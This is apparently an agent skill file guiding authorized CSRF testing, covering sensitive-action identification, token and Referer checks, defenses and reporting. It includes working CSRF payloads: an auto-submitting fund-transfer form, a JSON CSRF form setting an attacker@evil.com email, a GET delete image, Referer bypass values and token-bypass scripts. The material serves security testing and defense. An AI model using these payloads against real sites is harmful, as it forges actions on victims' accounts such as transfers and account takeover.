---
name: csrf
description: "Invoke this skill when the task is authorized testing of cross-site request forgery (CSRF): sensitive action identification, CSRF token and Referer validation checks, form/JSON/GET CSRF exploitation, token and SameSite bypasses, Burp and ZAP usage, reporting, and defenses."
---

<!-- Ported from AntiFox (AGPL-3.0), skills/csrf-testing -->

# CSRF (Cross-Site Request Forgery) Testing

## Overview

CSRF (Cross-Site Request Forgery) is an attack that abuses a user's logged-in state to perform unauthorized actions. This skill provides methods for detecting, exploiting, and defending against CSRF.

## Vulnerability Principle

- The attacker lures the user into visiting a malicious page
- The malicious page automatically sends a request to the target site
- The browser automatically attaches the user's authentication information (cookies, session)
- The target site mistakes it for a legitimate user action

## Testing Methodology

### 1. Identify Sensitive Actions

- Password change
- Email change
- Fund transfer
- Permission change
- Data deletion
- Status update

### 2. Detect the CSRF Token

**Check whether a token protects the request:**
```html
<!-- Token-protected -->
<form method="POST" action="/change-password">
  <input type="hidden" name="csrf_token" value="abc123">
  <input type="password" name="new_password">
</form>

<!-- No token protection - CSRF risk -->
<form method="POST" action="/change-email">
  <input type="email" name="new_email">
</form>
```

### 3. Verify Token Validity

**Test whether the token is predictable:**
- Whether the token is based on a timestamp
- Whether the token is based on the user ID
- Whether the token can be reused
- Whether the token is shared across multiple requests

### 4. Check Referer Validation

**Test whether the Referer check can be bypassed:**
```javascript
// Normal request
Referer: https://target.com/change-password

// Test bypasses
Referer: https://target.com.evil.com
Referer: https://evil.com/?target.com
Referer: (empty)
```

## Exploitation Techniques

### Basic CSRF Attack

**HTML form auto-submit:**
```html
<form action="https://target.com/api/transfer" method="POST" id="csrf">
  <input type="hidden" name="to" value="attacker_account">
  <input type="hidden" name="amount" value="10000">
</form>
<script>document.getElementById('csrf').submit();</script>
```

### JSON CSRF

**Bypass the Content-Type check:**
```html
<!-- Submit JSON using a form -->
<form action="https://target.com/api/update" method="POST" enctype="text/plain">
  <input name='{"email":"attacker@evil.com","ignore":"' value='"}'>
</form>
<script>document.forms[0].submit();</script>
```

### GET Request CSRF

**Attack using a GET request:**
```html
<img src="https://target.com/api/delete?id=123">
```

## Bypass Techniques

### Token Bypass

**If the token is in a cookie:**
```javascript
// If the token exists in both the cookie and the form
// try submitting only the token in the cookie
fetch('https://target.com/api/action', {
  method: 'POST',
  credentials: 'include',
  body: 'action=delete&id=123'
  // Does not include the csrf_token parameter, relies on the cookie
});
```

### SameSite Cookie Bypass

**Using subdomains:**
- If SameSite=Lax, GET requests can still carry the cookie
- Attack through a subdomain

### Double-Submit Cookie

**Bypass token validation:**
```html
<!-- If the token is in a cookie and the validation logic is flawed -->
<form action="https://target.com/api/action" method="POST">
  <input type="hidden" name="csrf_token" value="">
  <script>
    // Read the token from the cookie
    document.cookie.split(';').forEach(c => {
      if(c.trim().startsWith('csrf_token=')) {
        document.querySelector('input[name="csrf_token"]').value = 
          c.split('=')[1];
      }
    });
  </script>
</form>
```

## Tool Usage

### Burp Suite

**Use the CSRF PoC generator:**
1. Intercept the target request
2. Right-click -> Engagement tools -> Generate CSRF PoC
3. Test the generated PoC

### OWASP ZAP

```bash
# Use ZAP for a CSRF scan
zap-cli quick-scan --self-contained --start-options '-config api.disablekey=true' http://target.com
```

## Verification and Reporting

### Verification Steps

1. Confirm that the target action has no CSRF token protection
2. Craft a malicious request and verify that it executes
3. Assess the impact (data disclosure, privilege escalation, financial loss, etc.)
4. Record the complete PoC
5. Record the confirmed vulnerability with the `report_finding` tool (the platform's only entry point for findings): location, type, severity, reproduction steps/PoC, and remediation.

### Reporting Points

- Vulnerability location and affected action
- Attack scenario and scope of impact
- Complete exploitation steps and PoC
- Remediation advice (CSRF token, SameSite cookie, Referer validation, etc.)

## Defenses

### Recommended Measures

1. **CSRF token**
   - Every form contains a unique token
   - The token is stored in the session
   - Validate the token

2. **SameSite cookie**
   ```javascript
   Set-Cookie: session=abc123; SameSite=Strict; Secure
   ```

3. **Double-submit cookie**
   - The token exists in both the cookie and the form
   - Verify that the two match

4. **Referer validation**
   - Verify that the Referer is same-origin
   - Pay attention to how an empty Referer is handled

## Notes

- Test only in authorized testing environments
- Avoid causing real impact on user accounts
- Record all test steps
- Consider browser behavior differences
